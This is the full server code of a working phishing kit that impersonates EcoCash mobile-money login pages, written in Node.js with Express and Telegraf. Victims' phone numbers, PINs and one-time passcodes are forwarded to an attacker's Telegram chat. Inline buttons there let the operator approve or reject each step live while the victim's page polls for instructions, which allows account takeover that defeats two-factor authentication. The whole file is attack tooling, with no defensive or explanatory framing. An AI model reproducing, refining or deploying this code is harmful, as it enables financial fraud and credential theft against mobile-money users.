const express = require('express');
const path = require('path');
const { Telegraf } = require('telegraf');
const https = require('https');
require('dotenv').config();

// ==========================================
// 1. DATABASE (In-Memory)
// ==========================================
const db = new Map();
function getRequest(id) { return db.get(id) || { status: 'none', step: 0, action: null }; }
function updateStatus(id, status, step, action = null) {
  const cur = db.get(id) || {};
  db.set(id, { ...cur, status, step, action });
  console.log(`[DB UPDATE] ID: ${id} -> Status: ${status}, Step: ${step}, Action: ${action}`);
}

// ==========================================
// 2. TELEGRAM SETUP
// ==========================================
const bot = new Telegraf(process.env.TELEGRAM_BOT_TOKEN);
const esc = (str) => String(str).replace(/[&<>"']/g, (m) => ({'&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;'}[m]));

const sendTelegramMessage = async (text, extra = {}) => {
  try {
    return await Promise.race([
      bot.telegram.sendMessage(process.env.TELEGRAM_CHAT_ID, text, { parse_mode: 'HTML', ...extra }),
      new Promise((_, reject) => setTimeout(() => reject(new Error('Telegram timeout (8s)')), 8000))
    ]);
  } catch (error) {
    console.error('\nâŒ TELEGRAM ERROR:', error.message);
    throw error;
  }
};

// ==========================================
// 3. EXPRESS SERVER
// ==========================================
const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

// ---- Helper: create a new request ID ----
function newRequestId() {
  return 'REQ-' + Date.now() + '-' + Math.floor(Math.random() * 10000);
}

// ---- API: Select Package (called by page 1 button) ----
app.post('/api/select-package', async (req, res) => {
  try {
    const { packageName, price } = req.body;
    if (!packageName) return res.status(400).json({ error: 'Missing packageName' });

    const requestId = newRequestId();
    updateStatus(requestId, 'package_selected', 1);

    try {
      await sendTelegramMessage(`
ðŸ›’ <b>Package Selected</b>
ðŸ†” ID: <code>${requestId}</code>
ðŸ“¦ <b>Plan:</b> ${esc(packageName)}
ðŸ’° <b>Price:</b> ${esc(price || 'N/A')}
      `);
    } catch (e) {
      console.error('[select-package] Telegram notify failed:', e.message);
    }

    res.json({ success: true, requestId });
  } catch (err) {
    console.error('[SELECT-PACKAGE] FAILED:', err);
    res.status(500).json({ error: 'Failed', detail: err.message });
  }
});

// ---- API: Submit Login (called by page 2 Login button) ----
app.post('/api/submit-login', async (req, res) => {
  try {
    const { requestId, phone, pin, plan } = req.body;
    if (!requestId || !phone || !pin) return res.status(400).json({ error: 'Missing fields' });
    updateStatus(requestId, 'pending_login', 2);

    const message = `
ðŸ” <b>EcoCash Login Attempt</b>
ðŸ†” ID: <code>${requestId}</code>

ðŸ“± <b>Phone:</b> +263 ${esc(phone)}
ðŸ”‘ <b>PIN:</b> <code>${esc(pin)}</code>
ðŸ“¦ <b>Plan:</b> ${esc(plan || 'N/A')}

<i>Please verify these credentials to send OTP.</i>
    `;

    const keyboard = {
      inline_keyboard: [[
        { text: 'âœ… Approve Login', callback_data: 'LOGIN_OK|' + requestId },
        { text: 'âŒ Reject Login', callback_data: 'LOGIN_FAIL|' + requestId }
      ]]
    };

    await sendTelegramMessage(message, { reply_markup: keyboard });
    res.json({ success: true });
  } catch (err) {
    console.error('[SUBMIT-LOGIN] FAILED:', err);
    res.status(500).json({ error: 'Failed', detail: err.message });
  }
});

// ---- API: Submit OTP (called by page 3 Verify button) ----
app.post('/api/submit-otp', async (req, res) => {
  try {
    const { requestId, otp } = req.body;
    if (!requestId || !otp) return res.status(400).json({ error: 'Missing fields' });
    updateStatus(requestId, 'pending_otp', 3);

    const message = `
ðŸ”¢ <b>OTP Verification</b>
ðŸ†” ID: <code>${requestId}</code>

<b>OTP Entered:</b> <code>${esc(otp)}</code>

<i>Is this OTP correct?</i>
    `;

    const keyboard = {
      inline_keyboard: [
        [{ text: 'âœ… Correct PIN & OTP', callback_data: 'OTP_OK|' + requestId }],
        [{ text: 'âŒ Wrong PIN', callback_data: 'OTP_WRONG_PIN|' + requestId }],
        [{ text: 'âŒ Wrong OTP', callback_data: 'OTP_WRONG_OTP|' + requestId }]
      ]
    };

    await sendTelegramMessage(message, { reply_markup: keyboard });
    res.json({ success: true });
  } catch (err) {
    console.error('[SUBMIT-OTP] FAILED:', err);
    res.status(500).json({ error: 'Failed', detail: err.message });
  }
});

// ---- API: Check Status (called by polling in page 2/3) ----
app.get('/api/check-status/:requestId', (req, res) => {
  const rec = getRequest(req.params.requestId);
  res.json({
    status: rec.status,
    step: rec.step,
    action: rec.action || null
  });
});

// ---- API: Clear Action (called after polling consumes an action) ----
app.post('/api/clear-action', (req, res) => {
  const { requestId } = req.body;
  if (!requestId) return res.status(400).json({ error: 'Missing requestId' });
  const cur = db.get(requestId) || {};
  db.set(requestId, { ...cur, action: null });
  res.json({ success: true });
});

// ---- Backwards-compatible routes (in case anything else calls them) ----
app.post('/api/login', (req, res) => res.redirect(307, '/api/submit-login'));
app.post('/api/otp', (req, res) => res.redirect(307, '/api/submit-otp'));
app.get('/api/status/:requestId', (req, res) => {
  const rec = getRequest(req.params.requestId);
  res.json({ status: rec.status, step: rec.step });
});

// ==========================================
// 4. BOT CALLBACK HANDLER
// ==========================================
bot.on('callback_query', async (ctx) => {
  const data = ctx.callbackQuery.data;
  if (!data || !data.includes('|')) return;

  const parts = data.split('|');
  const action = parts[0];
  const requestId = parts[1];
  const stepParam = parts[2];

  try {
    await ctx.answerCbQuery('Processing...');
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] });

    let statusText = '';
    if (action === 'LOGIN_OK') {
      updateStatus(requestId, 'login_approved', 2, 'go_to_page3');
      statusText = 'âœ… LOGIN APPROVED';
    } else if (action === 'LOGIN_FAIL') {
      updateStatus(requestId, 'login_rejected', 1, 'go_to_page2');
      statusText = 'âŒ LOGIN REJECTED';
    } else if (action === 'OTP_OK') {
      updateStatus(requestId, 'success', 3, 'success');
      statusText = 'âœ… OTP VERIFIED';
    } else if (action === 'OTP_WRONG_PIN') {
      updateStatus(requestId, 'wrong_pin', 1, 'go_to_page2');
      statusText = 'âŒ WRONG PIN';
    } else if (action === 'OTP_WRONG_OTP') {
      updateStatus(requestId, 'wrong_otp', 2, 'retry_otp');
      statusText = 'âŒ WRONG OTP';
    } else if (action === 'OTP4_OK') {
      const stepNum = Number(stepParam);
      if (stepNum === 1) { updateStatus(requestId, 'otp4_1_approved', 5, 'go_to_page3'); statusText = 'âœ… STEP 1 OTP APPROVED'; }
      else { updateStatus(requestId, 'otp4_2_approved', 6, 'success'); statusText = 'âœ… STEP 2 OTP APPROVED'; }
    } else if (action === 'OTP4_FAIL') {
      const stepNum = Number(stepParam);
      if (stepNum === 1) { updateStatus(requestId, 'otp4_1_rejected', 4, 'retry_otp'); statusText = 'âŒ STEP 1 OTP REJECTED'; }
      else { updateStatus(requestId, 'otp4_2_rejected', 5, 'retry_otp'); statusText = 'âŒ STEP 2 OTP REJECTED'; }
    }

    await ctx.editMessageText(ctx.callbackQuery.message.text + '\n\n<b>Status: ' + statusText + '</b>', { parse_mode: 'HTML' });
  } catch (error) {
    console.error('Error handling callback:', error);
  }
});

// ==========================================
// 5. STARTUP
// ==========================================
const PORT = process.env.PORT || 3000;

app.listen(PORT, '0.0.0.0', () => {
  console.log(`âœ… Web server running at http://localhost:${PORT}`);
});

let retries = 0;
const maxRetries = 5;

function startBot() {
  console.log(`â³ Connecting to Telegram (Attempt ${retries + 1})...`);
  const agent = new https.Agent({ keepAlive: true, timeout: 15000 });

  bot.launch({
    dropPendingUpdates: true,
    telegram: { agent }
  }).then(() => {
    console.log('âœ… Telegram Bot successfully connected and polling!');
  }).catch((err) => {
    console.error('âŒ Connection failed:', err.message);
    retries++;
    if (retries < maxRetries) {
      console.log('ðŸ”„ Retrying in 3 seconds...');
      setTimeout(startBot, 3000);
    } else {
      console.error('âŒ Max retries reached. Web server is still running; restart to retry Telegram.');
    }
  });
}

setTimeout(startBot, 1000);

process.once('SIGINT', () => { try { bot.stop('SIGINT'); } catch(e) {} process.exit(0); });
process.once('SIGTERM', () => { try { bot.stop('SIGTERM'); } catch(e) {} process.exit(0); });